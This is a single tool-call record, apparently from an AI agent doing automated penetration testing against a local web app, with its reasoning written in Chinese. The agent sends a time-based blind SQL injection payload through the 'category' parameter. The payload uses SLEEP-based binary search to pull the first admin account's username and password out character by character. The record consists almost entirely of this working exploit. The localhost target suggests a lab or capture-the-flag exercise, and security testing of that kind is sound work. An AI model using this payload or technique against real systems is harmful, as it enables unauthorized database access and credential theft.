# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分确定第2字符ASCII值(范围97-102，测试>98)

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e98(b/c/d/e/f), 否则\u003c=98(a/b)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),2,1))\u003e98,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"二分确定第2字符ASCII值(范围97-102，测试\u003e98)","identifier":"sqli_time_blind_char2_narrow","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

